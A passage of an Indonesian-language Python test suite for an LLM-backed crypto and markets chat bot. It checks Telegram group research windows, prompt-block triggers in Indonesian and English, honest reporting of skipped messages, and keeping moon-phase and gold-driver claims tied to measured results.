    k = _tg._kalimat_jendela(24, False, diminta=24, maju=False)
    assert "TETAP tertunda" in k


def test_rentang_dipotong_di_dua_bulan():
    """Batas 2 bulan tetap berlaku walau user meminta lebih — dan pemotongannya
    DISEBUTKAN, tidak diam-diam."""
    k = _tg._kalimat_jendela(_tg.JAM_MAKS, False, diminta=4320, maju=True)
    assert "dipotong di 2 bulan" in k
    assert "sebutkan" in k.lower()


def test_pengantar_rentang_menyebut_lamanya():
    for jam, kata in ((168, "7 hari"), (720, "1 bulan"), (24, "24 jam")):
        k = _tg._kalimat_jendela(jam, False, diminta=jam, maju=True)
        assert kata in k, (jam, k)
        assert "MENYEBUT SENDIRI" in k


def test_kaki_sumber_tanpa_peringatan_tidak_meledak():
    """Run 33306560896 mati di sini setelah SELURUH pekerjaannya selesai: sebulan grup
    terkumpul (94 rb karakter), disaring jadi 3,8 rb, data verifikasi 10 rb terambil —
    lalu `catatan[:70]` dipanggil di cabang `if kaki:` padahal catatan boleh None.
    Kombinasinya (tidak ada peringatan audit TAPI ada kaki sumber) justru yang paling
    umum untuk jawaban yang baik-baik saja."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    blok = src[src.index("        kaki = jejak_sumber(brief"):]
    blok = blok[:blok.index("if send_message(")]
    assert "catatan" not in blok, "cabang kaki tidak boleh menyentuh catatan yang bisa None"
    # Dan log peringatannya harus berada di cabang yang menjamin catatan terisi.
    cabang = src[src.index("        if catatan:"):src.index("        # Kaki sumber disusun")]
    assert "catatan[:70]" in cabang

    # Kombinasi yang meledak itu memang bisa terjadi: audit bersih -> None.
    assert bot.peringatan_audit(None, None, "OK") is None


def test_asal_dan_tanggal_wajib_di_tiap_temuan():
    """Diminta user langsung: tiap hasil harus menyebut dari grup mana, bulan apa, tanggal
    berapa. Jendelanya bisa selebar dua bulan — tanpa tanggal, kabar kemarin tidak bisa
    dibedakan dari kabar tujuh minggu lalu."""
    akar = os.path.join(AKAR, "cloud", "prompts")
    pemulung = open(os.path.join(akar, "peran", "pemulung.md"), encoding="utf-8").read()
    kurator = open(os.path.join(akar, "peran", "kurator.md"), encoding="utf-8").read()
    pemeriksa = open(os.path.join(akar, "peran", "pemeriksa.md"), encoding="utf-8").read()
    chat = open(os.path.join(akar, "chat.md"), encoding="utf-8").read()

    # Pemungut menyalin tanggal apa adanya; pengubahan bentuk adalah tempat galat masuk.
    assert "DISALIN PERSIS" in pemulung and "YYYY-MM-DD" in pemulung
    assert "lebih baik DIBUANG daripada ditulis tanpa tanggal" in pemulung
    # Kurator tidak boleh memangkas asalnya demi menghemat baris.
    assert "dipertahankan utuh" in kurator and "grup + tanggal" in kurator
    # Pemeriksa mencetaknya di TIAP baris, bukan di catatan kaki.
    assert "GRUP DAN TANGGAL WAJIB ADA DI SETIAP BARIS" in pemeriksa
    assert "26 Agu 2026" in pemeriksa
    for v in ("COCOK", "MELESET", "SEBAGIAN", "TIDAK BISA"):
        baris = [b for b in pemeriksa.split(chr(10)) if v in b and "<ringkas>" in b]
        assert baris and all("<grup>" in b and "<tgl>" in b for b in baris), v
    assert "WAJIB membawa NAMA GRUP dan TANGGALNYA" in chat


def test_daftar_harga_dari_bot_ticker_dibuang():
    r"""Satu unggahan "BTC 109.231 +1,2% | ETH 4.412 ..." bisa 600 karakter tanpa satu pun
    klaim yang bisa diperiksa. Lolos utuh selama ini karena kelas \w menghitung digit
    sebagai huruf."""
    assert not _tg._layak("BTC 109.231 +1,2% | ETH 4.412 -0,3% | SOL 214,8 +3,1% | "
                          "BNB 892,4 +0,4% | XRP 2,91 -1,1% | ADA 0,79 +2,2%")
    assert not _tg._layak("$SOL 214 $BTC 109k $ETH 4412 $BNB 892 $XRP 2.9 $DOGE 0.21 "
                          "$ADA 0.79 $AVAX 24.1 $LINK 18")
    # Tapi tabel makro yang berguna TIDAK boleh ikut terbuang — rasionya berdekatan,
    # jadi jumlah angkanya yang membedakan, bukan rasio saja.
    assert _tg._layak("PCE 3,7% | inti 2,9% | konsensus 3,7% | sebelumnya 3,7% | "
                      "rilis 26/08 12:30 GMT")
    assert _tg._layak("Unlock ASTER 15% dari total pasokan dijadwalkan 12 September 2026, "
                      "sekitar 450 juta token")


def test_ekor_promo_kanal_dibuang_di_sisi_kode():
    """Kanal menempelkan ekor yang sama di TIAP unggahan. Dedup pesan-utuh tidak
    menangkapnya karena isi di atasnya berbeda — jadi ekor itu dibayar tokennya sekali
    per pesan, puluhan kali dalam satu permintaan, untuk nol informasi."""
    from datetime import datetime as _dt, timezone as _tz
    NL = chr(10)
    ekor = NL + "Join @cryptoalpha untuk sinyal harian" + NL + "Not financial advice. DYOR."
    d = _dt.now(_tz.utc)
    pesan = [("Alpha", None, d, isi + ekor) for isi in (
        "Unlock ASTER 15 persen dijadwalkan 12 September 2026 menurut dokumen resmi",
        "OpenEden bermitra dengan BNY untuk tokenisasi obligasi HYBOND pekan ini",
        "Flap kini mendukung DJTB sebagai quote token di jaringan BNB Chain")]
    hasil, hemat = _tg.buang_baris_berulang(pesan)
    assert hemat > 0
    assert all("cryptoalpha" not in h[3] for h in hasil)
    assert all("Unlock" in h[3] or "OpenEden" in h[3] or "Flap" in h[3] for h in hasil)
    # Baris yang cuma muncul sekali TIDAK boleh ikut terbuang.
    tunggal = [("A", None, d, "kabar tunggal yang cukup panjang untuk lolos saringan")]
    assert _tg.buang_baris_berulang(tunggal) == (tunggal, 0)


def test_pesan_tidak_dikosongkan_oleh_pembuangan_ekor():
    """Pesan yang isinya HANYA ekor berulang harus dipertahankan utuh — lebih baik
    membayar sedikit derau daripada menghapus isi yang mungkin berarti."""
    from datetime import datetime as _dt, timezone as _tz
    d = _dt.now(_tz.utc)
    ulang = "Join @cryptoalpha untuk sinyal harian tiap pagi dan malam hari ini"
    pesan = [("A", None, d, ulang) for _ in range(4)]
    hasil, _ = _tg.buang_baris_berulang(pesan)
    assert all(h[3] == ulang for h in hasil), "pesan tidak boleh jadi kosong"


def test_instruksi_shell_tidak_dikirim_saat_shell_tidak_ada():
    """Begitu brief tersedia, jalur chat memakai TOOLS_WEB — tanpa Bash. Mengirim
    "jalankan `python cloud/indicators.py`" ke model tanpa shell bukan cuma beban 1,4 rb
    karakter yang diulang di setiap putaran (sampai 24): ia menyuruh model melakukan
    sesuatu yang alatnya tidak ada, persis kekeliruan yang sudah terjadi di seed
    pemeriksa."""
    t = "apa yang menarik di telegram selama sebulan ini"
    dengan_shell = bot.build_chat_prompt(t)
    tanpa_shell = bot.build_chat_prompt(t, brief="[DATA] contoh")
    assert "Jalankan lewat Bash" in dengan_shell, "shell ada -> instruksinya harus ikut"
    assert "Jalankan lewat Bash" not in tanpa_shell
    assert "memori.py cari" in dengan_shell and "memori.py cari" not in tanpa_shell
    assert len(dengan_shell) - len(tanpa_shell) > 1200
    # Penandanya sendiri tidak boleh bocor ke prompt dalam keadaan mana pun.
    for p in (dengan_shell, tanpa_shell):
        assert "<!-- SHELL" not in p and "<!-- /SHELL" not in p
    # Yang dibuang HANYA perintah shell — panduan MCP dan format kesimpulan tetap ada.
    assert "mcp__coinmarketcap__" in tanpa_shell
    assert "KESIMPULAN" in tanpa_shell


def test_readme_menghitung_seed_dengan_benar():
    """README pernah menulis "Enam berkas" saat sudah ada sembilan. Angka yang salah di
    kalimat pembuka membuat pembaca berhenti mempercayai sisanya."""
    import re as _re
    teks = _readme()
    n = len([f for f in os.listdir(os.path.join(AKAR, "cloud", "prompts", "peran"))
             if f.endswith(".md")])
    kata = {6: "Enam", 7: "Tujuh", 8: "Delapan", 9: "Sembilan", 10: "Sepuluh"}[n]
    assert _re.search(kata + r" berkas di `cloud/prompts/peran/`", teks), \
        f"ada {n} seed, README harus menulis '{kata} berkas'"
    # Dan tiap seed harus disebut namanya di tabelnya.
    for f in sorted(os.listdir(os.path.join(AKAR, "cloud", "prompts", "peran"))):
        assert "`" + f + "`" in teks, f"seed {f} belum tercatat di tabel README"


def test_readme_mencatat_riset_telegram():
    """Fitur yang tidak ada di README praktis tidak diketahui siapa pun — termasuk oleh
    aku sendiri di sesi berikutnya."""
    teks = _readme()
    for klaim in ("Cabang riset grup Telegram", "tg_batas.json", "--sejak-terakhir",
                  "[KLAIM]", "[ANALISA]", "[PELUANG]", "[OBROLAN]",
                  "Ketidakpastian disebut"):
        assert klaim in teks, klaim
    # Gerbang pemicunya harus disebut, kalau tidak fiturnya terlihat seperti tidak jalan.
    assert '"tele"' in teks and '"telegram"' in teks


# ------------------------- fase bulan: fitur null yang harus TETAP null

def test_blok_fase_bulan_menyala_dan_tidak_bocor():
    """Acuannya 23 rb karakter — terlalu besar untuk ditempel di tiap pertanyaan. Blok
    ringkasnya hanya menyala saat memang ditanyakan."""
    for pesan in ("apakah purnama minggu ini bearish untuk btc?",
                  "ada pengaruh fase bulan ke harga bitcoin?",
                  "gimana kalau pakai lunar cycle buat timing entry"):
        assert "hasilnya NULL" in bot.build_chat_prompt(pesan), pesan
    for pesan in ("btc gimana menurutmu", "analisa sol", "halo"):
        assert "hasilnya NULL" not in bot.build_chat_prompt(pesan), pesan


def test_fase_bulan_dilarang_jadi_sinyal():
    """Yang membedakan jawaban benar dari jawaban yang terdengar pintar di sini bukan
    "hati-hati ya" melainkan angka. Blok promptnya harus MEMBAWA angkanya, karena tanpa
    itu model akan menjawab dari ingatan dan jatuh ke "masih diperdebatkan"."""
    p = bot.build_chat_prompt("apakah full moon bearish untuk btc?")
    for angka in ("0,883", "0,908", "0,969", "0,84"):
        assert angka in p, angka
    assert "Jangan menyajikannya sebagai" in p and "diperdebatkan" in p
    # Post-hoc adalah cara paling umum mitos ini dihidupkan lagi.
    assert "post-hoc" in p
    # Dan bot TIDAK boleh menjalankan ulang ujinya untuk menjawab: ephem/statsmodels
    # tidak terpasang di runner, dan kesimpulannya sudah tetap.
    assert "Jangan menjalankan ulang ujinya" in p


def test_acuan_fase_bulan_mencatat_reproduksinya():
    """Dokumen yang mengklaim dirinya dapat direproduksi harus benar-benar diuji, bukan
    dipercaya karena bunyinya meyakinkan — itu justru kesalahan yang diperingatkan
    dokumen itu sendiri."""
    d = open(os.path.join(AKAR, "cloud", "data", "moon_phase_btc.md"),
             encoding="utf-8").read()
    assert "4.9 Reproduksi independen" in d
    assert "0,9693" in d, "hasil reproduksi harus tercatat, bukan cuma diklaim cocok"
    # Koreksi yang ditemukan saat reproduksi tidak boleh dihapus diam-diam.
    assert "bergantung pada cara membagi bin" in d
    assert "+0,361" in d
    # Datanya ikut supaya siapa pun bisa mengulang.
    assert os.path.exists(os.path.join(AKAR, "cloud", "data",
                                       "btc_daily_bitstamp.csv.gz"))


def test_uji_lunar_tidak_dipanggil_jalur_jawaban():
    """ephem & statsmodels tidak terpasang di runner bot. Kalau ada jalur yang
    memanggilnya saat menjawab, ia akan gagal di produksi — dan tidak perlu ada, karena
    kesimpulannya sudah tetap."""
    for nama in ("bot_oneshot.py", "kategori.py", "indicators.py"):
        jalur = os.path.join(AKAR, "cloud", nama)
        if os.path.exists(jalur):
            assert "uji_lunar" not in open(jalur, encoding="utf-8").read(), nama
    src = open(os.path.join(AKAR, "cloud", "uji_lunar.py"), encoding="utf-8").read()
    assert "alat REPRODUKSI" in src


# ------------------------- campur bahasa: user menulis Indonesia + Inggris sekaligus

@pytest.mark.parametrize("pesan", [
    "bagaimana pergerakan btc untuk full moon nanti",
    "how will btc move on the next full moon",
    "is the upcoming new moon bearish for bitcoin",
    "does the lunar cycle affect btc price",
    "apakah moon phase ngaruh ke btc",
])
def test_blok_fase_bulan_juga_di_inggris(pesan):
    assert "hasilnya NULL" in bot.build_chat_prompt(pesan)


@pytest.mark.parametrize("pesan", [
    "anything interesting on my telegram",
    "what's new on telegram",
    "summarize my telegram groups",
    "check my telegram for alpha",
    "any job openings on telegram",
    "recap my tele groups",
    "find interesting info from tele",
])
def test_riset_grup_menyala_di_inggris(pesan):
    """Sisi Inggris gerbang ini sempat kosong sama sekali: "info menarik dari telegram"
    menyala, "anything interesting on my telegram" tidak. Gerbang yang hanya mengerti satu
    bahasa terasa seperti bot yang rusak sesekali."""
    assert bot.minta_telegram(pesan)


@pytest.mark.parametrize("pesan", [
    "kirim update ke telegram saya",
    "update webhook telegram",
    "check telegram bot status",
    "telegram bot token nya expired",
    "set my telegram notification",
    "send the summary to telegram",
    "balas lewat telegram ya",
])
def test_mengoperasikan_telegram_bukan_riset_grup(pesan):
    """Melebarkan gerbang ke find/check/update/summarize membuat kalimat soal PIPA botnya
    sendiri ikut tertangkap. Salah tangkap di sini mahal: ia membaca grup PRIBADI user
    tanpa diminta, dan memajukan penanda batas kalau analisanya sukses."""
    assert not bot.minta_telegram(pesan)


@pytest.mark.parametrize("pesan,jam", [
    ("info tele last week", 168),
    ("apa yang menarik di telegram past month", 720),
    ("telegram in the last 7 days", 168),
    ("tele over the last 3 days", 72),
    ("what's new on telegram this month", 720),
    ("telegram last 24 hours", 24),
    ("info tele today", 24),
    ("telegram yesterday", 48),
    ("tele for the last two weeks", 336),
])
def test_rentang_waktu_di_inggris(pesan, jam):
    assert bot.rentang_telegram(pesan) == jam


@pytest.mark.parametrize("pesan,fungsi", [
    ("what's happening with btc right now", "pantau"),
    ("monitor sol for me", "pantau"),
    ("is there anything new with btc", "pantau"),
    ("where will btc be in 3 months", "proyeksi"),
    ("predict eth price", "proyeksi"),
    ("what is your btc forecast", "proyeksi"),
])
def test_pemantauan_dan_proyeksi_di_inggris(pesan, fungsi):
    if fungsi == "pantau":
        assert bot.mode_pantau(pesan)
    else:
        assert bot._MINTA_PROYEKSI.search(pesan.lower())


def test_pemantauan_tidak_menelan_niat_transaksi():
    """Pelebaran ke Inggris tidak boleh membuat pertanyaan beli/jual ikut dijawab dengan
    kesimpulan gaya pemantauan — itu justru koreksi yang diminta user dulu."""
    assert not bot.mode_pantau("should i buy btc now")
    assert not bot._MINTA_PROYEKSI.search("btc price now")


def test_blok_pendapat_dan_kategori_kerja_di_inggris():
    for p in ("what do you think about sol", "your take on btc", "menurutmu sol gimana"):
        assert "mode-pendapat" not in bot.build_chat_prompt(p), "penanda blok bocor"
    # Blok pendapat harus benar-benar termuat, bukan cuma tidak error.
    isi_id = bot.build_chat_prompt("menurutmu sol gimana")
    isi_en = bot.build_chat_prompt("what do you think about sol")
    tanda = "mode-pendapat"
    assert len(isi_en) > 20000 and len(isi_id) > 20000
    assert tanda not in isi_en
    # Lowongan dalam bahasa Inggris harus memilih kategori grup yang sama.
    assert "kerja" in bot.kategori_telegram("any job openings on telegram")
    assert "kerja" in bot.kategori_telegram("cari lowongan di tele")
    assert "forex" in bot.kategori_telegram("check tele for gold news")


# ------------------------- pemborosan token: diukur, bukan diasumsikan

def test_pemicu_pendek_tidak_menyala_di_tengah_kata():
    """"ai" cocok di dalam "hai" dan "explain": sapaan "hai bot" ikut membawa 1.486
    karakter aturan industri AI, dan "ema" di dalam "kemarin" membawa 1.272 karakter peta
    korelasi ke pertanyaan yang tidak menyinggung EMA sama sekali."""
    assert not bot._pemicu_cocok("ai", "hai bot")
    assert not bot._pemicu_cocok("ai", "explain what an amm is")
    assert not bot._pemicu_cocok("ema", "kenapa btc turun kemarin")
    assert bot._pemicu_cocok("ai", "industri ai lagi gimana")
    assert bot._pemicu_cocok("ema", "ema21 ketembus")


def test_awalan_indonesia_tidak_ikut_dimatikan():
    """Batas kata di DEPAN tidak boleh dipasang untuk semua pemicu: bahasa Indonesia
    memakai awalan, dan "emas bagus dibeli sekarang?" adalah pertanyaan beli yang
    pemicunya berada di tengah "di-beli". Regresi ini hanya ketahuan karena diukur."""
    assert bot._pemicu_cocok("beli", "emas bagus dibeli sekarang?")
    assert bot._pemicu_cocok("banding", "bandingkan btc dan eth")
    assert bot._pemicu_cocok("pegang", "koin apa yang dipegang blackrock")
    p = bot.build_chat_prompt("emas bagus dibeli sekarang?")
    assert "rencana-posisi" not in p          # penanda tidak bocor
    assert len(p) > 39000, "blok rencana-posisi harus tetap termuat"


def test_pesan_multi_aset_tidak_memuat_seluruh_blok():
    """aset_dari_pesan() sengaja menolak memilih saat asetnya lebih dari satu — itu benar.
    Tapi akibatnya gagal-aman memuat SELURUH 14 blok: 54.948 karakter untuk "bandingkan
    btc dan eth", +19 rb dari pertanyaan crypto biasa, di tingkat BERAT yang 40 putaran."""
    banding = bot.build_chat_prompt("bandingkan btc dan eth")
    tunggal = bot.build_chat_prompt("analisa sol")
    assert len(banding) < 40000, len(banding)
    assert len(banding) - len(tunggal) < 3000, "perbandingan tidak boleh jauh lebih besar"
    # Blok yang jelas tidak nyambung TIDAK boleh ikut.
    for asing in ("hasilnya NULL", "Riset grup Telegram"):
        assert asing not in banding, asing
    # Tapi rumpunnya harus benar: crypto, bukan forex/saham.
    assert bot._jenis_ticker("BTC") == "crypto"
    assert bot._jenis_ticker("GC=F") == "forex"
    assert bot._jenis_ticker("NVDA") == "saham"
    # Perbandingan saham memilih rumpun saham.
    assert len(bot.build_chat_prompt("bandingkan nvda dan aapl")) < 40000


def test_penjelasan_kembar_diangkat_sekali():
    """derivatif.py menyisipkan catatan cara membaca 612 karakter ke keluarannya, identik
    untuk tiap aset. Dengan tiga aset ia dibayar tiga kali, di SETIAP putaran dari 24."""
    import json as _json
    W = "Funding POSITIF = long membayar short, jadi reli lebih rentan koreksi. " * 5
    mentah = {s: [("derivatif", _json.dumps({"simbol": s, "oi": i, "wajib_dibaca": W}))]
              for i, s in enumerate(("BTC", "ETH", "SOL"))}
    sebelum = sum(len(i) for v in mentah.values() for _, i in v)
    kepala, rapi = bot._angkat_bagian_kembar(mentah)
    sesudah = len(kepala) + sum(len(i) for v in rapi.values() for _, i in v)
    assert sesudah < sebelum * 0.6, (sebelum, sesudah)
    # Yang diangkat penjelasannya, BUKAN datanya.
    assert W[:40] in kepala
    for v in rapi.values():
        for _, isi in v:
            d = _json.loads(isi)
            assert "simbol" in d and "oi" in d and "wajib_dibaca" not in d
    # Satu aset: tidak ada yang kembar, jangan diubah.
    assert bot._angkat_bagian_kembar({"BTC": mentah["BTC"]}) == ("", {"BTC": mentah["BTC"]})
    # Keluaran yang bukan JSON dibiarkan apa adanya, bukan dibuang.
    bukan = {"BTC": [("x", "bukan json")], "ETH": [("x", "juga bukan")]}
    assert bot._angkat_bagian_kembar(bukan) == ("", bukan)


# ------------------------- bug yang ditemukan saat sapuan 2 Sep 2026

def test_jumlah_pesan_terlewat_bukan_angka_karangan():
    """Bug nyata: `break` dengan `dilompati += 1` melaporkan "1 pesan" untuk 160 yang
    benar-benar terlewat. Angka karangan di kalimat yang JUSTRU bertugas memberi tahu user
    berapa banyak yang hilang permanen — penandanya tetap maju, jadi yang terlewat tidak
    akan kembali."""
    from datetime import datetime as _dt, timedelta as _td, timezone as _tz
    monkey = _tg._peta_topik
    _tg._peta_topik = lambda k, e: {}
    try:
        n = _tg.MAKS_PER_GRUP * 5
        pesan = [_Pesan(f"kabar nomor {i} yang cukup panjang untuk lolos saringan", i + 1)
                 for i in range(n)]
        jejak = {}
        hasil = _tg.kumpulkan(jam=24, k=_Klien([_Dialog("Grup Ramai", pesan)]), jejak=jejak)
        lewat = jejak["lewat"]["Grup Ramai"]
        jumlah = lewat[0] if isinstance(lewat, tuple) else lewat
        assert jumlah == n - len(hasil), (jumlah, n - len(hasil))
        k = _tg._kalimat_lewat(jejak)
        assert str(jumlah) in k
    finally:
        _tg._peta_topik = monkey


def test_angka_terlewat_ditandai_batas_bawah_saat_plafon_scan():
    """Kalau plafon scan tersentuh, masih ada pesan di jendela yang tidak sempat DILIHAT
    sama sekali — jadi angkanya batas bawah, bukan jumlah. Melaporkannya sebagai jumlah
    pasti adalah bentuk lain dari angka karangan."""
    tanpa = _tg._kalimat_lewat({"lewat": {"A": (12, False)}})
    dengan = _tg._kalimat_lewat({"lewat": {"A": (12, True)}})
    assert "setidaknya" not in tanpa and "setidaknya" in dengan
    # Bentuk lama (int polos) tetap terbaca, bukan melempar.
    assert "12" in _tg._kalimat_lewat({"lewat": {"A": 12}})
    # Jatah TOTAL habis: grup berikutnya tidak dibaca sama sekali, dan itu disebut.
    habis = _tg._kalimat_lewat({"lewat": {"A": (5, False)}, "jatah_habis": True,
                                "grup_cocok": 30, "grup_terbaca": 6})
    assert "tidak sempat dibaca" in habis and "24 dari 30" in habis


def test_pengecualian_telegram_tidak_memblokir_permintaan_sah():
    """Pengecualian pipa bot sempat terlalu lebar: "notifikasi" polos memblokir "rangkum
    notifikasi penting di telegram", yang jelas permintaan riset."""
    for sah in ("rangkum notifikasi penting di telegram",
                "cari info soal bot trading di telegram",
                "info dari grup telegram tentang api ondo",
                "cek telegram dong ada apa"):
        assert bot.minta_telegram(sah), sah
    for pipa in ("set my telegram notification", "atur notifikasi telegram dong",
                 "update webhook telegram", "check telegram bot status"):
        assert not bot.minta_telegram(pipa), pipa


def test_semua_aset_tidak_dipindai_berulang():
    """_semua_aset menyapu peta 10.398 ticker SEC. Sempat dipanggil tiga kali untuk satu
    prompt — dua di antaranya di baris yang sama."""
    asli, n = bot._semua_aset, [0]
    bot._semua_aset = lambda t: (n.__setitem__(0, n[0] + 1), asli(t))[1]
    try:
        bot.build_chat_prompt("bandingkan btc dan eth")
    finally:
        bot._semua_aset = asli
    assert n[0] <= 2, f"dipindai {n[0]} kali"


def test_jendela_tahan_penanda_yang_bukan_dict():
    """muat_batas() memang menjamin dict, tapi jendela() dipanggil juga dari tempat lain
    dan kegagalannya akan menghentikan seluruh riset."""
    for buruk in ("rusak", None, [], 0):
        assert _tg.jendela(buruk) == (_tg.JAM_MAKS, True), buruk


@pytest.mark.parametrize("pesan", [
    "apakah purnama minggu ini bearish untuk btc",
    "bagaimana pergerakan btc untuk full moon nanti",
    "ada pengaruh fase bulan ke harga bitcoin",
    "gimana fase-fase bulan pengaruhnya ke btc",
    "bulan mati besok gimana btc",
    "new moon besok gimana",
    "does the lunar cycle affect btc",
    "supermoon efek ke pasar?",
    "gerhana bulan pengaruh ke pasar?",
    "astrologi buat trading works ga",
])
def test_fase_bulan_menyala_saat_disebut(pesan):
    assert "hasilnya NULL" in bot.build_chat_prompt(pesan)


@pytest.mark.parametrize("pesan", [
    "proyeksi btc bulan baru",          # "bulan baru" = bulan KALENDER baru
    "unlock aster bulan baru",
    "awal bulan baru biasanya gimana",
    "siklus bulanan funding rate gimana",   # "siklus bulan" cocok di dalam "bulanan"
    "performa btc siklus bulanan",
    "astro token gimana prospeknya",       # ASTRO adalah token sungguhan
    "analisa btc bulan ini",
    "rata rata bulanan btc berapa",
    "berapa lama lagi bulan depan ada unlock",
    "analisa sol",
])
def test_fase_bulan_tidak_menyala_saat_tidak_disebut(pesan):
    """Diminta user langsung: materi fase bulan HANYA muncul kalau ia menyebutnya. Enam
    dari kalimat ini dulu memicunya — "bulan baru" di Indonesia lazimnya berarti bulan
    kalender baru, "siklus bulan" cocok di dalam "siklus bulanan", dan ASTRO adalah nama
    token sungguhan."""
    assert "hasilnya NULL" not in bot.build_chat_prompt(pesan)


def test_model_dilarang_mengangkat_fase_bulan_sendiri():
    """Blok yang tidak dimuat menutup satu arah saja. Model masih bisa menambahkan
    "menjelang purnama" dari priornya sendiri di analisa yang tidak menanyakannya — dan
    itu menanamkan kaitan yang datanya justru membantah."""
    for pesan in ("analisa sol", "btc gimana menurutmu",
                  "carikan informasi menarik dari telegram saya"):
        p = bot.build_chat_prompt(pesan)
        assert "hanya dibahas kalau USER menyebutnya" in p, pesan
    # Tapi TIDAK di sapaan: ia tidak akan pernah menyinggung fase bulan, dan penjaga
    # ukuran prompt sapaan (<18 rb) ada justru untuk mencegah penambahan semacam ini.
    # Rumahnya seed inti, yang dimuat tepat untuk pertanyaan pasar dan riset Telegram.
    assert "hanya dibahas kalau USER" not in bot.build_chat_prompt("halo")
    # Jalur analisa terstruktur punya pagar yang sama, dan memang tidak punya bloknya.
    a = open(os.path.join(AKAR, "cloud", "prompts", "analisa.md"), encoding="utf-8").read()
    assert "hanya dibahas kalau USER menyebutnya" in a
    for berkas in ("analisa_pasar.md", "narasi.md", "foto.md"):
        isi = open(os.path.join(AKAR, "cloud", "prompts", berkas), encoding="utf-8").read()
        assert "purnama" not in isi.lower(), berkas
    # Pagarnya harus RINGKAS: ia dibayar di setiap pesan, termasuk sapaan.
    i = p.index("Fase bulan (purnama")
    assert len(p[i:p.index("\n", i)]) < 230


def test_hasil_ukur_mengalahkan_tabel_acuan_emas():
    """gold_drivers.md menulis "CPI di atas forecast -> gold turun (KUAT)" dan menyamakan
    peringkatnya dengan NFP. Pengukuran repo ini sendiri (kejutan.py, 178 rilis) membantah
    keduanya: selisih hari rilis +0,16% — berlawanan tanda, di bawah lantai derau 0,3%,
    dan tandanya berbalik antar rezim maupun di luar sampel. Sementara NFP bertahan di
    kelima potongan. Tanpa aturan pendahuluan, model menerima dua sumber yang bertabrakan
    tanpa tahu mana yang menang."""
    d = open(os.path.join(AKAR, "cloud", "data", "gold_drivers.md"),
             encoding="utf-8").read()
    assert "SUDAH DIUKUR" in d
    assert "TIDAK ADA EDGE ARAH" in d and "BERTAHAN" in d
    assert "hasil ukur mengalahkan tabel" in d.lower()
    # Angka yang jujur: yang dikutip adalah paruh akhir, bukan gabungan yang optimistis.
    assert "-0,31%" in d or "−0,31%" in d
    # Peringkat lama tidak boleh berdiri tanpa peringatan.
    i = d.index("Federal Funds Rate  >  NFP = CPI")
    assert "membantahnya" in d[i:i + 400]

    for berkas in ("analisa_pasar.md", "chat.md"):
        p = open(os.path.join(AKAR, "cloud", "prompts", berkas), encoding="utf-8").read()
        assert "MENGALAHKAN tabel arah" in p, berkas
        assert "yield RIIL" in p, berkas


def test_aturan_emas_tidak_dibayar_pertanyaan_lain():
    """Aturannya hanya berguna untuk emas. Menaruhnya di INTI berarti membayarnya di
    setiap sapaan — kesalahan yang sudah terjadi sekali dengan pagar fase bulan."""
    for gold in ("emas bagus dibeli sekarang?", "analisa gold"):
        assert "MENGALAHKAN tabel arah" in bot.build_chat_prompt(gold), gold
    for lain in ("halo", "analisa sol", "carikan informasi menarik dari telegram saya"):
        assert "MENGALAHKAN tabel arah" not in bot.build_chat_prompt(lain), lain
    assert len(bot.build_chat_prompt("halo")) < 18000


def test_pullback_tidak_dilaporkan_nol_saat_tak_terukur():
    """Crypto dari CoinGecko di candle HARIAN tidak punya high/low sama sekali
    (open=high=low=close di 366/366, mutu approx_close_only). Syarat "low menyentuh EMA21
    lalu close di atasnya" jadi mustahil terpenuhi, dan sinyalnya dilaporkan "0 kejadian"
    seolah memang tidak pernah terjadi. Nol yang berarti TIDAK TERUKUR jauh lebih
    menyesatkan daripada nol yang berarti TIDAK ADA."""
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "bt", os.path.join(AKAR, "cloud", "backtest.py"))
    bt = importlib.util.module_from_spec(spec)
    sys.modules["bt"] = bt
    spec.loader.exec_module(bt)

    # Candle close-only: open=high=low=close, naik lalu mundur ke EMA21.
    harga = [10 + i * 0.35 for i in range(40)] + [24 - i * 0.22 for i in range(12)]
    tanpa = [[i * 86400000, h, h, h, h, 1.0] for i, h in enumerate(harga)]
    hasil = bt.cari_pemicu(tanpa)
    assert "pullback_ke_ema21_PROKSI_CLOSE" in hasil, list(hasil)
    assert "pullback_ke_ema21_saat_uptrend" not in hasil, \
        "nama tidak boleh sama dengan yang diukur dari high/low asli"

    # Candle dengan low sungguhan: nama aslinya yang dipakai.
    asli = [[i * 86400000, h, h * 1.02, h * 0.97, h, 1.0] for i, h in enumerate(harga)]
    hasil2 = bt.cari_pemicu(asli)
    assert "pullback_ke_ema21_saat_uptrend" in hasil2
    assert "pullback_ke_ema21_PROKSI_CLOSE" not in hasil2


def test_backtest_bisa_diuji_di_timeframe_lain():
    """Metode intraday tidak bisa diuji dengan candle harian. Dan untuk crypto, 4h justru
    punya data LEBIH BAIK: native dengan high/low asli, sementara harian tidak punya."""
    src = open(os.path.join(AKAR, "cloud", "backtest.py"), encoding="utf-8").read()
    assert '"--tf"' in src and '"4h"' in src
    assert "ambil_candle(simbol, args.pasar, args.tf)" in src
    assert "def ambil_candle(simbol, pasar, tf=" in src
    # Alasannya wajib tertulis, kalau tidak orang berikutnya mengembalikannya ke 1d.
    assert "approx_close_only" in src and "native" in src


def test_acuan_gaya_mentor_tidak_mengklaim_edge():
    """Angka 4 jam-nya berasal dari 30 hari di mana KETUJUH koin naik. Di jendela seperti
    itu sinyal long apa pun menang — persis jebakan yang sudah didokumentasikan di
    moon_phase_btc.md (Patil 2025: CAGR 32% yang ternyata kalah dari beli-dan-tahan)."""
    d = open(os.path.join(AKAR, "cloud", "data", "gaya_kalimasada.md"),
             encoding="utf-8").read()
    assert "lantai acak" in d and "koin NAIK di jendela 30 hari" in d
    assert "JANGAN menyebutnya teruji" in d
    assert "mustahil menyala di harian" in d or "mustahil diukur" in d
    # Diuji juga di pasar TURUN, lewat 14 tahun BTC dengan OHLC sungguhan.
    assert "Temuan 3" in d and "pasar beruang" in d
    assert "tidak ada edge arah yang bisa dipisahkan dari derau" in d.lower()
    assert "lebih buruk daripada masuk" in d, "arah temuan tidak boleh diperhalus"
    # Batasnya wajib ikut: yang diukur peluang menang tanpa stop/target, dan BTC saja.
    assert "tanpa stop maupun target" in d and "BTC saja" in d


def _muat_backtest():
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "bt", os.path.join(AKAR, "cloud", "backtest.py"))
    bt = importlib.util.module_from_spec(spec)
    sys.modules["bt"] = bt
    spec.loader.exec_module(bt)
    return bt


def test_timeframe_dilaporkan_apa_adanya():
    """Keluaran backtest.py memaku label "(timeframe harian)" apa pun --tf-nya. Dengan
    --tf 4h, horizon 20 candle berarti 3,3 hari — bukan 20 hari — dan model membaca label
